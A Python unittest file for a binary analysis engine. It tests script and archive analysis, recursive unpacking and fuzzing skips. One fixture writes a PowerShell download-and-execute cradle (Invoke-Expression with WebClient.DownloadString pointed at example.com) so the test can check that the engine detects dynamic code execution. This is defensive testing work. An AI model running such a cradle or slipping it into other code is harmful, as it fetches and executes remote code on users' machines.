"""
Tests for binary analysis engine.
"""

import unittest
from unittest.mock import Mock, patch
from pathlib import Path
import tempfile
import asyncio
import zipfile

from siorf.binary_analysis.engine import BinaryAnalysisEngine


class TestBinaryAnalysisEngine(unittest.TestCase):
    """Test binary analysis engine."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.config = {
            "binary_analysis": {
                "enabled": True,
                "static_analysis": {"enabled": True},
                "dynamic_analysis": {"enabled": True},
                "fuzzing": {"enabled": True},
                "exploit_development": {"enabled": True}
            }
        }
        self.engine = BinaryAnalysisEngine(config=self.config)
    
    def test_engine_initialization(self):
        """Test engine initialization."""
        self.assertIsNotNone(self.engine)
        self.assertIsNotNone(self.engine.binary_detector)
        self.assertIsNotNone(self.engine.pe_parser)
        self.assertIsNotNone(self.engine.elf_parser)
        self.assertIsNotNone(self.engine.universal_parser)
    
    def test_cleanup(self):
        """Test engine cleanup."""
        # Should not raise exception
        try:
            asyncio.run(self.engine.cleanup())
        except Exception as e:
            self.fail(f"cleanup() raised {e} unexpectedly")

    def test_analyze_script_with_profile(self):
        """Engine should analyze universal artifacts with recursive/correlation outputs."""
        with tempfile.NamedTemporaryFile(delete=False, suffix=".ps1") as f:
            f.write(b"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.com')\n")
            temp_path = f.name

        try:
            result = asyncio.run(self.engine.analyze_binary(temp_path, analysis_type="comprehensive", profile="malware"))
            self.assertEqual(result["format"], "script")
            self.assertEqual(result["profile"], "malware")
            self.assertIn("correlation", result)
            self.assertIn("static_analysis", result)
            vuln_types = {item["type"] for item in result["static_analysis"].get("vulnerabilities", [])}
            self.assertIn("dynamic_code_execution", vuln_types)
        finally:
            Path(temp_path).unlink()

    def test_recursive_archive_summary(self):
        """Engine should summarize embedded artifacts from bundles."""
        with tempfile.NamedTemporaryFile(delete=False, suffix=".zip") as f:
            temp_path = f.name

        try:
            with zipfile.ZipFile(temp_path, "w") as archive:
                archive.writestr("payloads/test.ps1", "Invoke-Expression 'calc'")
                archive.writestr("docs/readme.txt", "hello")

            result = asyncio.run(self.engine.analyze_binary(temp_path, analysis_type="static", profile="deep"))
            self.assertEqual(result["format"], "archive")
            self.assertTrue(any(item["name"] == "payloads/test.ps1" for item in result["recursive_artifacts"]))
        finally:
            Path(temp_path).unlink()

    def test_nested_archive_recursion(self):
        """Recursive unpacker should descend into nested zip-like bundles."""
        with tempfile.NamedTemporaryFile(delete=False, suffix=".zip") as f:
            temp_path = f.name

        try:
            inner_bytes = tempfile.NamedTemporaryFile(delete=False, suffix=".jar")
            inner_bytes.close()
            try:
                with zipfile.ZipFile(inner_bytes.name, "w") as inner:
                    inner.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0")
                    inner.writestr("classes.dex", b"dex\n035\x00WebView addJavascriptInterface")

                with zipfile.ZipFile(temp_path, "w") as outer:
                    outer.writestr("nested/app.jar", Path(inner_bytes.name).read_bytes())

                result = asyncio.run(self.engine.analyze_binary(temp_path, analysis_type="static", profile="deep"))
                self.assertTrue(any(item["name"].startswith("nested/app.jar") for item in result["recursive_artifacts"]))
            finally:
                Path(inner_bytes.name).unlink()
        finally:
            Path(temp_path).unlink()

    def test_static_analysis_metadata_only_for_non_native_artifact(self):
        """Non-native artifacts should not run fake native CFG/function passes."""
        with tempfile.NamedTemporaryFile(delete=False, suffix=".zip") as f:
            f.write(b"PK\x03\x04" + b"\x00" * 128)
            temp_path = f.name

        try:
            result = asyncio.run(
                self.engine.static_analysis(
                    temp_path,
                    binary_info={"architecture": "generic", "artifact_type": "archive"},
                )
            )
            self.assertEqual(result.get("analysis_mode"), "metadata_only")
            self.assertIs(result.get("instruction_heuristics_trusted"), False)
            self.assertEqual(result.get("instructions"), [])
            self.assertEqual(result.get("functions"), [])
            self.assertEqual(result.get("cfg", {}).get("basic_blocks"), 0)
        finally:
            Path(temp_path).unlink()

    def test_fuzz_binary_skips_non_native_artifact(self):
        """Fuzzing should refuse generic/container artifacts instead of assuming x64."""
        with tempfile.NamedTemporaryFile(delete=False, suffix=".ps1") as f:
            f.write(b"Write-Host 'hello from script artifact'\n")
            temp_path = f.name

        try:
            result = asyncio.run(
                self.engine.fuzz_binary(
                    temp_path,
                    max_iterations=1,
                    original_filename="artifact.ps1",
                )
            )
            self.assertEqual(result.get("status"), "skipped")
            self.assertIn("supported target ISA", result.get("error", ""))
        finally:
            Path(temp_path).unlink()

    def test_analyze_binary_includes_analysis_flow_for_script_artifact(self):
        """End-to-end analyze should expose analysis_flow and metadata-only static for scripts."""
        with tempfile.NamedTemporaryFile(delete=False, suffix=".ps1") as f:
            f.write(b"Write-Host 'probe'\n")
            temp_path = f.name

        try:
            result = asyncio.run(
                self.engine.analyze_binary(
                    temp_path,
                    analysis_type="static",
                    profile="deep",
                    original_filename="deploy.ps1",
                )
            )
            self.assertIn("analysis_flow", result)
            self.assertEqual(result["analysis_flow"]["format"], "script")
            self.assertEqual(result["analysis_flow"]["native_static_analysis"], "metadata_only")
            self.assertFalse(result["analysis_flow"]["dynamic_eligible"])
            self.assertEqual(result["static_analysis"].get("analysis_mode"), "metadata_only")
            self.assertIn("disassembly_cpu", result["binary_info"])
        finally:
            Path(temp_path).unlink()


if __name__ == '__main__':
    unittest.main()

